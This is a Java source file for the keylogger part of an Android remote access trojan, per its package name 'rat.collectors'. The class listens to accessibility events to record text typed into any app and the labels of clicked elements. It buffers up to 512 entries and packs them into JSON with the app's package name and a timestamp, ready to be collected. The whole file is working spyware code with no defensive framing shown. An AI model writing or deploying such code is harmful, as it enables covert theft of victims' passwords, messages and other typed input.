package com.reconstruction.rat.collectors;

import android.view.accessibility.AccessibilityEvent;

import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

public final class Keylogger {

    private static final int MAX_BUFFER = 512;

    private final List<String> buffer = new ArrayList<>();

    public synchronized void onEvent(AccessibilityEvent event) {
        if (event == null) {
            return;
        }
        try {
            if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                CharSequence text = event.getText() == null || event.getText().isEmpty()
                        ? null : event.getText().get(0);
                if (text != null) {
                    push(text.toString());
                }
            } else if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED) {
                CharSequence label = event.getContentDescription();
                if (label != null) {
                    push("[" + label + "]");
                }
            }
        } catch (Exception ignored) {
        }
    }

    private void push(String value) {
        buffer.add(value);
        while (buffer.size() > MAX_BUFFER) {
            buffer.remove(0);
        }
    }

    public synchronized JSONObject drain(String packageName) {
        JSONObject json = new JSONObject();
        try {
            StringBuilder sb = new StringBuilder();
            for (String item : buffer) {
                sb.append(item);
            }
            buffer.clear();
            json.put("package", packageName == null ? "" : packageName);
            json.put("text", sb.toString());
            json.put("ts", System.currentTimeMillis());
        } catch (Exception ignored) {
        }
        return json;
    }

    public synchronized String peek() {
        StringBuilder sb = new StringBuilder();
        for (String item : buffer) {
            sb.append(item);
        }
        return sb.toString();
    }
}
